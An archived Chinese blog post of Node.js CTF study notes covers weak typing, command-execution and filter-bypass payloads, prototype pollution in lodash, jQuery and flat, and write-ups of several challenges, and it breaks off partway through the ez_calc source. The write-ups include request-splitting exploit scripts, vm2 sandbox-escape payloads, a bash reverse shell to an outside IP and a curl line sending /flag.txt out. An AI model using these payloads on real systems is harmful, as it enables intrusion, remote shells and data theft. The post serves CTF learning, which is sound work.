---
title: nodejs学习
author: xyaxxya
blog_name: Yiyi
blog_url: https://xyaxxya.github.io/
source_url: https://xyaxxya.github.io/posts/20764.html
published_at: '2024-07-22'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- nodejs
- web
- CTF
- 代码审计
- 原型污染
- ssrf
summary: NodeJS nodejs和vue的关系 ‌ ‌Node.js和‌Vue.js的关系 ‌‌12 Node.js是一种在服务器端运行的JavaScript运行时环境，而Vue.js是一个用于构建用户界面的JavaScript框架。Node.js负责处理服务器端逻辑，如HTTP请…
license: 版权归原作者所有
content_hash: sha256:dd28db2034d9dd54a86a476e808653576d55f74f5d00fbddffb056865dd651de
---

> **原文标题**：nodejs学习
> **作者 / 博客**：xyaxxya（[Yiyi](https://xyaxxya.github.io/)）
> **原文链接**：<https://xyaxxya.github.io/posts/20764.html>
> **发布日期**：2024-07-22 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## NodeJS[#](#nodejs)

### nodejs和vue的关系[#](#nodejs%E5%92%8Cvue%E7%9A%84%E5%85%B3%E7%B3%BB)

‌**‌[Node.js](https://www.baidu.com/s?word=Node.js&sa=re_dqa_zy)和‌[Vue.js](https://www.baidu.com/s?word=Vue.js&sa=re_dqa_zy)的关系**‌‌12

Node.js是一种在服务器端运行的JavaScript运行时环境，而Vue.js是一个用于构建用户界面的JavaScript框架。Node.js负责处理服务器端逻辑，如HTTP请求和数据访问，而Vue.js负责管理客户端逻辑，如用户界面呈现和交互。两者通过AJAX通信协同工作，Vue.js应用程序向Node.js服务器发送请求，并使用服务器返回的数据更新UI。

‌**详细描述**‌

Node.js是一个基于Chrome V8引擎的JavaScript运行时环境，用于构建服务器端应用程序。它使用事件驱动和非阻塞I/O模型，可以高效处理大量并发请求。Vue.js是一个渐进式JavaScript框架，用于构建响应式用户界面。它支持组件化开发，提供数据绑定和响应式系统，简化UI开发。

在实际项目中，Node.js通常用作Vue.js应用程序的后端服务器，处理与数据库、文件系统或其他后端服务的交互逻辑。Vue.js则用于构建前端用户界面，提供交互功能和数据可视化。这种组合提供了全栈JavaScript应用程序开发的强大解决方案。

‌**总结**‌

结合使用Node.js和Vue.js的优势包括：快速开发、可扩展性、全栈解决方案、社区支持和资源丰富。Node.js和Vue.js的结合使得开发人员能够高效地构建功能强大且易于维护的全栈应用程序。

### http服务[#](#http%E6%9C%8D%E5%8A%A1)

> var声明变量
>
> require导入模块

js复制

```js
var http = require('http');

http.createServer(function (req, res) {
    res.writeHead(200, {'Content-Type': 'text/plain'});
    res.write('yiyi\n');
    res.end('Hello World\n');

}).listen(8888);

console.log('Server running at http://127.0.0.1:8888/');
```

![image-20240722104713766](./images/01.webp)

### 大小写函数[#](#%E5%A4%A7%E5%B0%8F%E5%86%99%E5%87%BD%E6%95%B0)

toLowerCase()

toUpperCase()

text复制

```
在Character.toUpperCase()函数中，字符ı会转变为I，字符ſ会变为S。
在Character.toLowerCase()函数中，字符İ会转变为i，字符K会转变为k。
```

### nodejs弱类型比较[#](#nodejs%E5%BC%B1%E7%B1%BB%E5%9E%8B%E6%AF%94%E8%BE%83)

**字符与数值比较**

数字与字符串比较：将纯数字字符串转为数字后再进行比较

字符串和字符串比较：将第一个字符串的第一个字符转为ascii码后再比较

非数字型字符串与数字比较都是false

![image-20240722110523126](./images/02.webp)

**数组比较**

空数组之间比较永远为False

数组之间比较只比较第一个值

对第一个值采用前面总结的比较方法，数组与非数值型字符串比较，数组永远小于非数值型字符串，数组与数值型字符串比较，取第一个之后按前面的方法进行比较

![image-20240722110703768](./images/03.webp)

**其他关键字比较**

null->空

undefined->没定义

NaN->非数值

![image-20240722111021504](./images/04.webp)

**MD5绕过**

![image-20240722112330453](./images/05.webp)

text复制

```
?a[x]=1&b[x]=2
```

**编码绕过**

- 16进制编码

text复制

```
console.log("a"==="\x61"); //True
```

- unicode编码

text复制

```
console.log("a"==="\u0061"); //True
```

- base64编码

text复制

```
console.log(Buffer.from("dGVzdA==","base64").toString()); //test
```

![image-20240722112900556](https://yiyyyyi.oss-cn-beijing.aliyuncs.com/img/image-20240722112900556.png)

**特殊字符绕过**

text复制

```
toUpperCase()转大写时有下面2个字符
"ı".toUpperCase() == 'I'    ascii码：305

"ſ".toUpperCase() == 'S'    ascii码：383
```

text复制

```
toLowerCase()转小写也有2个字符"K".toLowerCase() == 'k'
"K".charCodeAt() = 8490 这是个闪光的K
而真正的K是75的ascii0130 String.fromCharCode(0130).toLowerCase() == 'x' 返回为真 可以测试
```

### 危险函数[#](#%E5%8D%B1%E9%99%A9%E5%87%BD%E6%95%B0)

#### 命令执行[#](#%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C)

##### exec()[#](#exec)

text复制

```
require('child_process').exec('open /System/Applications/Calculator.app'); // 弹出本地计算器，windows 系统用 calc 命令
```

##### eval()[#](#eval)

text复制

```
console.log(eval("document.cookie"));
// 执行 document.cookie
console.log("document.cookie");
// 输出 document.cookie
```

常见命令执行payload

text复制

```
require('child_process').spawnSync('ls',['.']).stdout.toString()

require('child_process').spawnSync('cat',['fl00g.txt']).stdout.toString()

require('child_process').execSync('cat fl*').toString()

global.process.mainModule.constructor._load('child_process').execSync('cat fl*').toString()
```

### 文件读写[#](#%E6%96%87%E4%BB%B6%E8%AF%BB%E5%86%99)

#### 写文件[#](#%E5%86%99%E6%96%87%E4%BB%B6)

##### writeFileSync()[#](#writefilesync)

text复制

```
require('fs').writeFileSync('input.txt','sss');
```

![image-20240722113806684](./images/06.webp)

##### writeFile()[#](#writefile)

text复制

```
require('fs').writeFile('input.txt', 'test',(err) => {})
```

![image-20240722113854794](./images/07.webp)

#### 读文件[#](#%E8%AF%BB%E6%96%87%E4%BB%B6)

##### readFileSync()[#](#readfilesync)

text复制

```
require('fs').readFileSync('/etc/passwd', 'utf-8')
```

##### readFile()[#](#readfile)

text复制

```
require('fs').readFile('/etc/passwd', 'utf-8', (err, data) => {
if (err) throw err;
console.log(data);
})
```

#### 字符拼接[#](#%E5%AD%97%E7%AC%A6%E6%8B%BC%E6%8E%A5)

##### 原语句:[#](#%E5%8E%9F%E8%AF%AD%E5%8F%A5)

text复制

```
require("child_process").execSync('open /System/Applications/Calculator.app/')
```

##### 变形语句[#](#%E5%8F%98%E5%BD%A2%E8%AF%AD%E5%8F%A5)

text复制

```
require("child_process")['exe'%2b'Sync']['open /System/Applications/Calculator.app/'] // (%2b 就是`+`的url编码)
require('child_process')["exe".concat("cSync")]("open /System/Applications/Calculator.app/")
```

#### 编码绕过[#](#%E7%BC%96%E7%A0%81%E7%BB%95%E8%BF%87)

##### 原语句:[#](#%E5%8E%9F%E8%AF%AD%E5%8F%A5-2)

text复制

```
require("child_process").execSync('open /System/Applications/Calculator.app/')
```

##### 变形语句[#](#%E5%8F%98%E5%BD%A2%E8%AF%AD%E5%8F%A5-2)

十六进制

text复制

```
require("child_process")["\x65\x78\x65\x63\x53\x79\x6e\x63"]('cat flag.txt') //execSync
```

相当于

text复制

```
require("child_process")[execSync]('cat flag.txt')
```

unicode

text复制

```
require("child_process")["\u0065\u0078\u0065\u0063\u0053\u0079\u006E\u0063"]('cat flag.txt')
```

相当于

text复制

```
require("child_process")[execSync]('cat flag.txt')
```

base64

text复制

```
eval(Buffer.from('cmVxdWlyZSgiY2hpbGRfcHJvY2VzcyIpLmV4ZWNTeW5jKCdvcGVuIC9TeXN0ZW0vQXBwbGljYXRpb25zL0NhbGN1bGF0b3IuYXBwLycp','base64').toString())
```

模板拼接

text复制

```
require("child_process")[`${`${`exe`}cSync`}`]('open /System/Applications/Calculator.app/')
```

![image-20240722131228731](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722131228731.png)

### NodeJS SSRF[#](#nodejs-ssrf)

![image-20240722131344005](https://github.com/xyaxxya/PicGo/raw/main/img/image-20240722131344005.png)

### nodejs原型链污染[#](#nodejs%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93)

#### 原型是什么-prototype原型[#](#%E5%8E%9F%E5%9E%8B%E6%98%AF%E4%BB%80%E4%B9%88-prototype%E5%8E%9F%E5%9E%8B)

原型是继承的基础

一个很简答的继承的例子

js复制

```js
function Father(){
    this.first_name = 'John';
    this.last_name = 'David';
}

function Son(){
    this.first_name = 'Mike';
}
Son.prototype = new Father();
let son = new Son();
console.log(`name:${son.first_name} ${son.last_name}`); //name:Mike David
```

在son需要找last_name的时候他就会在`son.__proto__`去找，如果找不到就会在`son.__proto__.__proto__`中去找，直到找到null为止

![image-20240722141441879](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722141441879.png)

从这里可以看出，当我们对son的原型属性修改之后，会影响到另外一个具有相同原型属性的对象，不难看出我们是通过设置了`__proto__`的值来影响原型的属性

js复制

```js
function Father(){
    this.first_name = 'John';
    this.last_name = 'David';
}

function Son(){
    this.first_name = 'Mike';
}

// console.log(Son.__proto__);
Son.prototype = new Father();
let son = new Son();
son.__proto__.last_name = 'yiyi';
console.log(`son Name:${son.last_name}`); //son Name:yiyi
let secondson = new Son();
console.log(`Secondson Name:${secondson.last_name}`); //Secondson Name:yiyi
// console.log(`name:${son.first_name} ${son.last_name}`);
console.log(son.__proto__); //Father { first_name: 'John', last_name: 'yiyi' }
```

![image-20240722142043990](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722142043990.png)

![image-20240722142622124](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722142622124.png)

但是在这个例子中,原型并没有被污染

js复制

```js
function merge(target, source) {
    for (let key in source) {
        if (key in source && key in target) {
            merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
}

let o1 = {};
let o2 = { a: 1, "__proto__": { b: 2 } };
merge(o1, o2);
console.log(o1.a, o1.b); //1 2

o3 = {};
console.log(o3.b); //undefined
```

在这个例子中，原型没有被污染的原因是因为`merge`函数只复制了`source`对象自身的属性，而没有复制原型链上的属性。这是因为在`for...in`循环中，`key`是`source`对象自身的属性名，而不是原型链上的属性名。

在JavaScript中，`for...in`循环会遍历对象自身的属性和原型链上的属性。然而，`hasOwnProperty`方法可以用来检查一个属性是否是对象自身的属性，而不是从原型链上继承的属性。

在这个例子中，`merge`函数使用了`hasOwnProperty`方法来检查`key`是否是`source`对象自身的属性。如果是，就将这个属性复制到`target`对象中。如果不是，就跳过这个属性。

因此，`merge`函数只复制了`source`对象自身的属性，而没有复制原型链上的属性。这就是为什么在这个例子中，原型没有被污染的原因。

![image-20240722143755745](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722143755745.png)

我们可以用JSON解析的方式使其污染，在JSON解析下，`__proto__`会被认为是一个真正的键名，而不代表原型，所以在遍历o2时会存在这个key

js复制

```js
function merge(target, source) {
    for (let key in source) {
        if (key in source && key in target) {
            merge(target[key], source[key]);
        } else {
            target[key] = source[key];
        }
    }
}

let o1 = {};
let o2 = JSON.parse('{"a": 1, "__proto__": { "b": 2 }}');
merge(o1, o2);
console.log(o1.a, o1.b); //1 2

o3 = {};
console.log(o3.b); //2
```

![image-20240722145745695](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722145745695.png)

#### Lodash 模块原型链污染[#](#lodash-%E6%A8%A1%E5%9D%97%E5%8E%9F%E5%9E%8B%E9%93%BE%E6%B1%A1%E6%9F%93)

##### lodash.merge 方法[#](#lodashmerge-%E6%96%B9%E6%B3%95)

通过`__proto__`污染，就如同上面的列子一样。这里的 if 判断可以绕过，最终进入 object [key] = value 的赋值操作。

javascript复制

```javascript
var lodash= require('lodash');
var payload = '{"__proto__":{"whoami":"Vulnerable"}}';
var a = {};
console.log("Before whoami: " + a.whoami);
lodash.merge({}, JSON.parse(payload));
console.log("After whoami: " + a.whoami);
123456
```

##### lodash.defaultsDeep 方法[#](#lodashdefaultsdeep-%E6%96%B9%E6%B3%95)

（CVE-2019-10744）Lodash 库中的 defaultsDeep 函数可能会被包含 constructor 的 [Payload](https://so.csdn.net/so/search?q=Payload&spm=1001.2101.3001.7020) 诱骗添加或修改 Object.prototype
a.constructor返回创建实例对象的 Object 构造函数的引用，我感觉相当于是这个对象的原型类，然后修改其prototype属性

javascript复制

```javascript
const mergeFn = require('lodash').defaultsDeep;
const payload = '{"constructor": {"prototype": {"whoami": "Vulnerable"}}}'
function check() {
    mergeFn({}, JSON.parse(payload));
        if (({})[`a0`] === true) {
                console.log(`Vulnerable to Prototype Pollution via ${payload}`);
                    }
                }
check();
123456789
```

> payload：{“type”:“test”,“content”:{“prototype”:{“constructor”:{“a”:“b”}}}}

##### jQuery CVE-2019-11358 原型污染漏洞[#](#jquery-cve-2019-11358-%E5%8E%9F%E5%9E%8B%E6%B1%A1%E6%9F%93%E6%BC%8F%E6%B4%9E)

[jQuery CVE-2019-11358 原型污染漏洞分析和修复建议](https://www.anquanke.com/post/id/177093)
版本小于3.4.0时

javascript复制

```javascript
$.extend(true,{},JSON.parse('{"__proto__":{"aa":"hello"}}'))
1
```

Jquery可以用$.extend将两个字典merge

## #

#### **validator**[#](#validator)

> 在Node.js中，"validator"是一个常用的数据验证库，用于验证和处理不同类型的数据。它提供了一组方便的函数和方法，用于验证字符串、数字、日期、URL、电子邮件等常见数据类型的有效性。

express-validator中lodash在版本4.17.17以下存在原型链污染漏洞
payload如下

text复制

```
{
	"a": {"__proto__": {"test": "testvalue"}}, "a\"].__proto__[\"test": 222
}
```

我们的目标是污染system_open为yes，稍微修改下payload

text复制

```
{
    "password":"D0g3_Yes!!!",
    "a": {"__proto__": {"system_open": "yes"}}, "a\"].__proto__[\"system_open": "yes"
}
```

#### flat[#](#flat)

<https://blog.p6.is/AST-Injection/>

flat可以原型链污染，pug可以模板rce，直接拿POC打：

text复制

```
{"__proto__.hero":{"name":"奇亚纳"},
    "__proto__.block": {
        "type": "Text",
        "line": "process.mainModule.require('child_process').execSync('cat /flag > /app/static/1.txt')"
    }}
```

## 例题[#](#%E4%BE%8B%E9%A2%98)

### GYCTF2020]Node Game[#](#gyctf2020-node-game)

源码

js复制

```js
var express = require('express');
var app = express();
var fs = require('fs');
var path = require('path');
var http = require('http');
var pug = require('pug');
var morgan = require('morgan');
const multer = require('multer');

app.use(multer({ dest: './dist' }).array('file'));
app.use(morgan('short'));

app.use("/uploads", express.static(path.join(__dirname, '/uploads')));
app.use("/template", express.static(path.join(__dirname, '/template')));

app.get('/', function(req, res) {
    var action = req.query.action ? req.query.action : "index";
    if (action.includes("/") || action.includes("\\")) {
        res.send("Errrrr, You have been Blocked");
    }
    file = path.join(__dirname + '/template/' + action + '.pug');
    var html = pug.renderFile(file);
    res.send(html);
});

app.post('/file_upload', function(req, res) {
    var ip = req.connection.remoteAddress;
    var obj = { msg: '' };
    if (!ip.includes('127.0.0.1')) {
        obj.msg = "only admin's ip can use it";
        res.send(JSON.stringify(obj));
        return;
    }
    fs.readFile(req.files[0].path, function(err, data) {
        if (err) {
            obj.msg = 'upload failed';
            res.send(JSON.stringify(obj));
        } else {
            var file_path = '/uploads/' + req.files[0].mimetype + "/";
            var file_name = req.files[0].originalname;
            var dir_file = __dirname + file_path + file_name;
            if (!fs.existsSync(__dirname + file_path)) {
                try {
                    fs.mkdirSync(__dirname + file_path);
                } catch (error) {
                    obj.msg = "file type error";
                    res.send(JSON.stringify(obj));
                    return;
                }
            }
            try {
                fs.writeFileSync(dir_file, data);
                obj = { msg: 'upload success', filename: file_path + file_name };
            } catch (error) {
                obj.msg = 'upload failed';
            }
            res.send(JSON.stringify(obj));
        }
    });
});

app.get('/source', function(req, res) {
    res.sendFile(path.join(__dirname + '/template/source.txt'));
});

app.get('/core', function(req, res) {
    var q = req.query.q;
    var resp = "";
    if (q) {
        var url = 'http://localhost:8081/source?' + q;
        console.log(url);
        var trigger = blacklist(url);
        if (trigger === true) {
            res.send("
error occurs!

");
        } else {
            try {
                http.get(url, function(resp) {
                    resp.setEncoding('utf8');
                    resp.on('error', function(err) {
                        if (err.code === "ECONNRESET") {
                            console.log("Timeout occurs");
                            return;
                        }
                    });
                    resp.on('data', function(chunk) {
                        try {
                            resps = chunk.toString();
                            res.send(resps);
                        } catch (e) {
                            res.send(e.message);
                        }
                    }).on('error', (e) => {
                        res.send(e.message);
                    });
                });
            } catch (error) {
                console.log(error);
            }
        }
    } else {
        res.send("search param 'q' missing!");
    }
});

function blacklist(url) {
    var evilwords = ["global", "process", "mainModule", "require", "root", "child_process", "exec", "\"", "'", "!"];
    var arrayLen = evilwords.length;
    for (var i = 0; i < arrayLen; i++) {
        const trigger = url.includes(evilwords[i]);
        if (trigger === true) {
            return true;
        }
    }
}

var server = app.listen(8081, function() {
    var host = server.address().address;
    var port = server.address().port;
    console.log("Example app listening at http://%s:%s", host, port);
});
```

#### 攻击流程[#](#%E6%94%BB%E5%87%BB%E6%B5%81%E7%A8%8B)

1.对/core路由发起切分攻击，请求/core的同时还向/source路由发出上传文件的请求
2.由于/路由是先读取/template/目录下的pug文件再将其渲染到当前界面，因此应该上传包含命令执行的pug文件；文件虽然默认上传至/upload/目录下，但可以通过目录穿越将文件上传到/template目录
3.访问上传到/template目录下包含命令执行的pug文件

python复制

```python
import requests

payload = """ HTTP/1.1
Host: 127.0.0.1
Connection: keep-alive

POST /file_upload HTTP/1.1
Host: 127.0.0.1
Content-Length: {}
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarysAs7bV3fMHq0JXUt

{}""".replace('\n', '\r\n')

body = """------WebKitFormBoundarysAs7bV3fMHq0JXUt
Content-Disposition: form-data; name="file"; filename="lmonstergg.pug"
Content-Type: ../template

-var x = eval("glob"+"al.proce"+"ss.mainMo"+"dule.re"+"quire('child_'+'pro'+'cess')['ex'+'ecSync']('cat /flag.txt').toString()")
-return x
------WebKitFormBoundarysAs7bV3fMHq0JXUt--

""".replace('\n', '\r\n')

payload = payload.format(len(body), body) \
    .replace('+', '\u012b')             \
    .replace(' ', '\u0120')             \
    .replace('\r\n', '\u010d\u010a')    \
    .replace('"', '\u0122')             \
    .replace("'", '\u0a27')             \
    .replace('[', '\u015b')             \
    .replace(']', '\u015d') \
    + 'GET' + '\u0120' + '/'

session = requests.Session()
session.trust_env = False
response1 = session.get('http://64caffe1-5cae-4f79-8c0b-300dda542922.node5.buuoj.cn:81/core?q=' + payload)
response = session.get('http://64caffe1-5cae-4f79-8c0b-300dda542922.node5.buuoj.cn:81/?action=lmonstergg')
print(response.text)
```

### [HZNUCTF 2023 final]eznode[#](#hznuctf-2023-final-eznode)

[Nodejs vm/vm2沙箱逃逸_nodejs vm2-CSDN博客](https://blog.csdn.net/qq_61768489/article/details/130138439)

[vm沙箱逃逸初探 | XiLitter](https://xilitter.github.io/2023/01/31/vm沙箱逃逸初探/index.html)

![image-20240722085351426](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722085351426.png)

提示尝试查看源码，最直观的就是`node.js`配置错误造成的源码泄露了，直接访问`app.js`获得页面源码

js复制

```js
const express = require('express');
const app = express();
const { VM } = require('vm2');

app.use(express.json());

const backdoor = function () {
    try {
        new VM().run({}.shellcode);
    } catch (e) {
        console.log(e);
    }
}

const isObject = obj => obj && obj.constructor && obj.constructor === Object;
const merge = (a, b) => {
    for (var attr in b) {
        if (isObject(a[attr]) && isObject(b[attr])) {
            merge(a[attr], b[attr]);
        } else {
            a[attr] = b[attr];
        }
    }
    return a
}
const clone = (a) => {
    return merge({}, a);
}

app.get('/', function (req, res) {
    res.send("POST some json shit to /.  no source code and try to find source code");
});

app.post('/', function (req, res) {
    try {
        console.log(req.body)
        var body = JSON.parse(JSON.stringify(req.body));
        var copybody = clone(body)
        if (copybody.shit) {
            backdoor()
        }
        res.send("post shit ok")
    }catch(e){
        res.send("is it shit ?")
        console.log(e)
    }
})

app.listen(3000, function () {
    console.log('start listening on port 3000');
});
```

学习一下相关知识

内置模块的函数

1. **`require()`**

   javascript复制

   ```javascript
   const express = require('express');
   ```

   `require()`函数用于加载Node.js模块或文件。例如，`require('express')`加载了Express框架，使你能够使用其提供的功能。
2. **`console.log()`**

   javascript复制

   ```javascript
   console.log(req.body);
   console.log(e);
   ```

   `console.log()`是Node.js中用于在控制台输出信息的函数，它通常用于调试目的。
3. **`JSON.parse()` 和 `JSON.stringify()`**

   javascript复制

   ```javascript
   var body = JSON.parse(JSON.stringify(req.body));
   ```

   `JSON.parse()`用于将JSON格式的字符串转换成JavaScript对象，而`JSON.stringify()`则将JavaScript对象转换成JSON字符串。在上面的例子中，`JSON.stringify(req.body)`将请求体转换成字符串，然后`JSON.parse()`又将其转换回对象，但这实际上是不必要的，因为`req.body`已经是一个对象。
4. **`app.listen()`**

   javascript复制

   ```javascript
   app.listen(3000, function () {
       console.log('start listening on port 3000');
   });
   ```

   `app.listen()`是Express框架中的方法，用于启动HTTP服务器并监听特定的端口。在这个例子中，服务器将在3000端口上监听。

Express框架相关的函数

1. **`app.use()`**

   javascript复制

   ```javascript
   app.use(express.json());
   ```

   `app.use()`是Express的中间件注册函数。在这个例子中，它注册了一个JSON解析中间件，使得服务器能够解析JSON格式的POST请求体。
2. **`app.get()` 和 `app.post()`**

   javascript复制

   ```javascript
   app.get('/', function (req, res) {});
   app.post('/', function (req, res) {});
   ```

   这些方法用于定义路由处理函数。`app.get()`定义了处理GET请求的路由，`app.post()`定义了处理POST请求的路由。`req`参数是请求对象，包含了客户端发送的所有信息；`res`参数是响应对象，用于向客户端发送数据。

自定义函数

1. **`backdoor()`**

   javascript复制

   ```javascript
   const backdoor = function () {};
   ```

   这个函数尝试在一个沙箱环境中运行潜在的恶意代码，这是一个非常危险的操作，因为它可能允许远程代码执行。
2. **`isObject()`**

   javascript复制

   ```javascript
   const isObject = obj => obj && obj.constructor && obj.constructor === Object;
   ```

   这个函数用于检查一个变量是否是普通的JavaScript对象。
3. **`merge()`**

   javascript复制

   ```javascript
   const merge = (a, b) => {};
   ```

   这个函数用于合并两个对象，如果对象中有嵌套的对象，它会递归地进行合并。
4. **`clone()`**

   javascript复制

   ```javascript
   const clone = (a) => {};
   ```

   这个函数用于创建一个对象的深拷贝，使用`merge()`函数实现。

传入一个json数据，经过json.parse函数解析，再通过clone()函数复制到copybody中

![image-20240722090830557](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722090830557.png)

vm2会执行shellcode属性里面的内容，我们需要将该属性污染成vm2沙箱逃逸的payload即可执行命令，exp

json复制

```json
{"shit":"1","__proto__":{"shellcode":"let res = import('./app.js'); res.toString.constructor('return this')().process.mainModule.require('child_process').execSync('whoami').toString();"}}
```

json复制

```json
(' + function(){
	TypeError.prototype.get_process = f=>f.constructor("return process")();
	try{
		Object.preventExtensions(Buffer.from("")).a = 1;
	}catch(e){
		return e.get_process(()=>{}).mainModule.require("child_process").execSync("whoami").toString();
	}
}+')()
```

json复制

```json
(' + function(){
	try{
		Buffer.from(new Proxy({}, {
			getOwnPropertyDescriptor(){
				throw f=>f.constructor("return process")();
			}
		}));
	}catch(e){
		return e(()=>{}).mainModule.require("child_process").execSync("whoami").toString();
	}
}+')()
```

json复制

```json
(function (){
    TypeError[`${`${`prototyp`}e`}`][`${`${`get_proces`}s`}`] = f=>f[`${`${`constructo`}r`}`](`${`${`return this.proces`}s`}`)();
    try{
        Object.preventExtensions(Buffer.from(``)).a = 1;
    }catch(e){
        return e[`${`${`get_proces`}s`}`](()=>{}).mainModule[`${`${`requir`}e`}`](`${`${`child_proces`}s`}`)[`${`${`exe`}cSync`}`](`cat /flag`).toString();
    }
})()
```

没有回显，反斜杠转义，bash里面单引号不行就换双引号

json复制

```json
{"shit":1,"__proto__":{"shellcode":"let res = import('./app.js');res.toString.constructor(\"return this\")().process.mainModule.require(\"child_process\").execSync('bash -c \"bash -i >& /dev/tcp/101.37.27.18/4444 0>&1\"').toString();"}}
```

![image-20240722092054164](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722092054164.png)

![image-20240722092115217](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722092115217.png)

### [西湖论剑 2022]real_ez_node[#](#%E8%A5%BF%E6%B9%96%E8%AE%BA%E5%89%91-2022-real-ez-node)

![image-20240722093816221](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722093816221.png)

app.js

js复制

```js
var createError = require('http-errors');
var express = require('express');
var path = require('path');
var fs = require('fs');
const lodash = require('lodash')
var cookieParser = require('cookie-parser');
var logger = require('morgan');
var session = require('express-session');
var index = require('./routes/index');
var bodyParser = require('body-parser');//解析,用req.body获取post参数
var app = express();
app.use(bodyParser.json());
app.use(bodyParser.urlencoded({extended: false}));
app.use(cookieParser());
app.use(session({
  secret : 'secret', // 对session id 相关的cookie 进行签名
  resave : true,
  saveUninitialized: false, // 是否保存未初始化的会话
  cookie : {
    maxAge : 1000 * 60 * 3, // 设置 session 的有效时间，单位毫秒
  },
}));
// view engine setup
app.set('views', path.join(__dirname, 'views'));
app.set('view engine', 'ejs');
// app.engine('ejs', function (filePath, options, callback) {    // 设置使用 ejs 模板引擎
//   fs.readFile(filePath, (err, content) => {
//       if (err) return callback(new Error(err))
//       let compiled = lodash.template(content)    // 使用 lodash.template 创建一个预编译模板方法供后面使用
//       let rendered = compiled()

//       return callback(null, rendered)
//   })
// });
app.use(logger('dev'));
app.use(express.static(path.join(__dirname, 'public')));
app.use('/', index);
// app.use('/challenge7', challenge7);
// catch 404 and forward to error handler
app.use(function(req, res, next) {
  next(createError(404));
});

// error handler
app.use(function(err, req, res, next) {
  // set locals, only providing error in development
  res.locals.message = err.message;
  res.locals.error = req.app.get('env') === 'development' ? err : {};

  // render the error page
  res.status(err.status || 500);
  res.render('error');
});

module.exports = app;
```

index.js

js复制

```js
var express = require('express');
var http = require('http');
var router = express.Router();
const safeobj = require('safe-obj');
router.get('/',(req,res)=>{
  if (req.query.q) {
    console.log('get q');
  }
  res.render('index');
})
router.post('/copy',(req,res)=>{
  res.setHeader('Content-type','text/html;charset=utf-8')
  var ip = req.connection.remoteAddress;
  console.log(ip);
  var obj = {
      msg: '',
  }
  if (!ip.includes('127.0.0.1')) {
      obj.msg="only for admin"
      res.send(JSON.stringify(obj));
      return
  }
  let user = {};
  for (let index in req.body) {
      if(!index.includes("__proto__")){
          safeobj.expand(user, index, req.body[index])
      }
    }
  res.render('index');
})

router.get('/curl', function(req, res) {
    var q = req.query.q;
    var resp = "";
    if (q) {
        var url = 'http://localhost:3000/?q=' + q
            try {
                http.get(url,(res1)=>{
                    const { statusCode } = res1;
                    const contentType = res1.headers['content-type'];

                    let error;
                    // 任何 2xx 状态码都表示成功响应，但这里只检查 200。
                    if (statusCode !== 200) {
                      error = new Error('Request Failed.\n' +
                                        `Status Code: ${statusCode}`);
                    }
                    if (error) {
                      console.error(error.message);
                      // 消费响应数据以释放内存
                      res1.resume();
                      return;
                    }

                    res1.setEncoding('utf8');
                    let rawData = '';
                    res1.on('data', (chunk) => { rawData += chunk;
                    res.end('request success') });
                    res1.on('end', () => {
                      try {
                        const parsedData = JSON.parse(rawData);
                        res.end(parsedData+'');
                      } catch (e) {
                        res.end(e.message+'');
                      }
                    });
                  }).on('error', (e) => {
                    res.end(`Got error: ${e.message}`);
                  })
                res.end('ok');
            } catch (error) {
                res.end(error+'');
            }
    } else {
        res.send("search param 'q' missing!");
    }
})
module.exports = router;
```

猜测是[原型链](https://so.csdn.net/so/search?q=原型链&spm=1001.2101.3001.7020)污染，`__proto__`被过滤，使用`constructor.prototype`

![image-20240722094915229](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722094915229.png)

访问/copy的ip被限制，通过访问/curl利用HTTP走私向/copy发送POST请求，然后污染原型链实现代码执行。curl路由只有q参数可控

text复制

```
{"shit":"1","__proto__":{"shellcode":"let res = import('./app.js'); res.toString.constructor('return this')().process.mainModule.require('child_process').execSync('whoami').toString();"}}
```

POST道

python复制

```python
import urllib.parse
import requests

payload = ''' HTTP/1.1

POST /copy HTTP/1.1
Host: 127.0.0.1
Content-Type: application/json
Connection: close
Content-Length: 155

{"constructor.prototype.outputFunctionName":"x;global.process.mainModule.require('child_process').exec('curl 101.37.27.18:4444/`cat /flag.txt`');var x"}
'''.replace("\n", "\r\n")

def encode(data):
    tmp = u""
    for i in data:
        tmp += chr(0x0100 + ord(i))
    return tmp

payload = encode(payload)
print(payload)

r = requests.get('http://node4.anna.nssctf.cn:28807/curl?q=' + urllib.parse.quote(payload))
print(r.text)
```

![image-20240722100733444](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722100733444.png)

#### [GFCTF 2021]ez_calc[#](#gfctf-2021-ez-calc)

题目提示

text复制

```
1.别想太复杂，试着传传其他数据类型
2.字符串的length和数组的length是不一样的。你能将自己的payload逃逸出来吗。注：本题所有提示都只针对登陆后的操作。
```

![image-20240722101425663](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722101425663.png)

小写得是admin大写得是ADMIN。考点是toUpperCase函数进行大写转换的时候存在漏洞，也就是字符`ı`会变成`I`
这两个字符的“大写”是I和S。也就是说"ı".toUpperCase() == ‘I’，“ſ”.toUpperCase() == ‘S’。通过这个小特性可以绕过一些限制
同样的"K"的“小写”字符是k，也就是"K".toLowerCase() == ‘k’.

text复制

```
在Character.toUpperCase()函数中，字符ı会转变为I，字符ſ会变为S。
在Character.toLowerCase()函数中，字符İ会转变为i，字符K会转变为k。
```

admın/admin123

成功对接

![image-20240722101811761](https://gitee.com/zxydsg/yiyi_blog/raw/master/image-20240722101811761.png)

源码在f12中可以看到

js复制

```js
let calc = req.body.calc;
let flag = false;
//waf
for (let i = 0; i < calc.length; i++) {
    if (flag || "/(flc'\".".split``.some(v => v == calc[i])) {
        flag = true;
